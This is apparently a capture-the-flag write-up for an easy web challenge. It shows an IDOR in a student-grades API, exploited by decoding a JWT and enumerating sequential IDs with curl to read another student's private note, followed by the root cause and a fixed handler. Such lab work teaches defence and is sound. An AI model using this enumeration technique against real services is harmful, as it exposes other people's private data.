# Reto 1 — EduLab: Las notas de Manuel

- **Category:** Web (Fácil) — 100 pts, 49 solves
- **Author:** emanuelle
- **Instance:** http://chals.tropicalhunters.com:9015
- **Flag:** `TH{idor_n0tas_privadas_de_manuel}`

## Statement (verbatim)

> En el módulo "Mis calificaciones" cada alumno debería ver únicamente sus propias
> notas, pero la pantalla consulta las calificaciones por identificador numérico de
> alumno. Averigua el identificador de otro estudiante (Manuel) y lee la observación
> privada de su examen de Seguridad Operacional.

Credentials given by the challenge:

```
usuario: ana
contraseña: VPJPW5HAYuAUP8uf
```

## Vulnerability

**IDOR (Insecure Direct Object Reference) — broken object-level authorization.**

`GET /api/grades/{id}` returns the grade record for whatever numeric ID is in the
path. The handler authenticates the caller (the JWT cookie is read) but never
authorizes the *resource*: it does not compare the requested `id` against the
token's `sub` claim. Authentication is enforced; authorization is not.

That is the whole bug. Everything else is enumeration.

## Exploitation

### 1. Log in, learn your own ID

`POST /api/auth/login` returns a session cookie:

```
edulab_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMDAxIiwidXNlcm5hbWUiOiJhbmEiLCJ1c2VyX2xldmVsIjoiZXN0dWRpYW50ZSJ9...
```

Decoding the JWT payload:

```json
{"sub":"1001","username":"ana","user_level":"estudiante"}
```

So **ana = student 1001**. The ID space is small and sequential, so this single
value tells us where to start enumerating.

### 2. Confirm the endpoint trusts the path parameter

```sh
curl -s -b cookies.txt http://chals.tropicalhunters.com:9015/api/grades/1001
```

```json
{"student":{"id":"1001","name":"Ana (tú)"},
 "grades":[{"studentId":"1001","course":"Navegación Aérea","score":8.5,"note":"Buen avance."},
           {"studentId":"1001","course":"Meteorología","score":7,"note":"Repasar interpretación de METAR."}]}
```

The response is keyed purely by the URL segment.

### 3. Enumerate neighbouring IDs

Sweeping 995–1015:

```
1001 -> {'id': '1001', 'name': 'Ana (tú)'}
1002 -> {'id': '1002', 'name': 'Manuel'}
1003 -> {'id': '1003', 'name': 'Luis'}
others -> {'name': '?'}
```

**Manuel = 1002.**

### 4. Read Manuel's private note

```sh
curl -s -b cookies.txt http://chals.tropicalhunters.com:9015/api/grades/1002
```

```json
{"student":{"id":"1002","name":"Manuel"},
 "grades":[{"studentId":"1002","course":"Navegación Aérea","score":9.8,"note":"Excelente."},
           {"studentId":"1002","course":"Seguridad Operacional","score":10,
            "note":"Nota privada: TH{idor_n0tas_privadas_de_manuel}"}]}
```

Flag, in the *Seguridad Operacional* record as the statement predicted.

## Root cause

The handler looks like this in essence:

```js
// broken
const grades = await db.gradesFor(req.params.id);
return json(grades);
```

The fix is to derive the object identity from the authenticated principal, never
from client-supplied input, or to check the two agree:

```js
// fixed
const token = verifyCookie(req);
if (token.sub !== req.params.id) return forbidden();
return json(await db.gradesFor(token.sub));
```

Three general takeaways:

1. **Authentication ≠ authorization.** Verifying *who you are* says nothing about
   *what you may read*. Every object-level read needs its own ownership check.
2. **Never take the object ID from the client when an authoritative one exists.**
   The JWT already carries `sub`; the path parameter is redundant and untrusted.
3. **Sequential numeric IDs make IDOR trivially enumerable.** Opaque identifiers
   (UUIDs) raise the cost but do not fix the flaw — the authorization check does.

## Reproduce

```sh
python3 solve.py          # or: python3 reto1/solve.py
```

The script logs in, extracts `sub` from the JWT, enumerates IDs until it finds a
name that is not `?`/self, and prints the flag from the *Seguridad Operacional*
note.

> The instance is shared across all stations and restarts every 30 minutes, so
> IDs and generated data are temporary. The ID *space* stays stable, so the sweep
> remains valid after a reset.
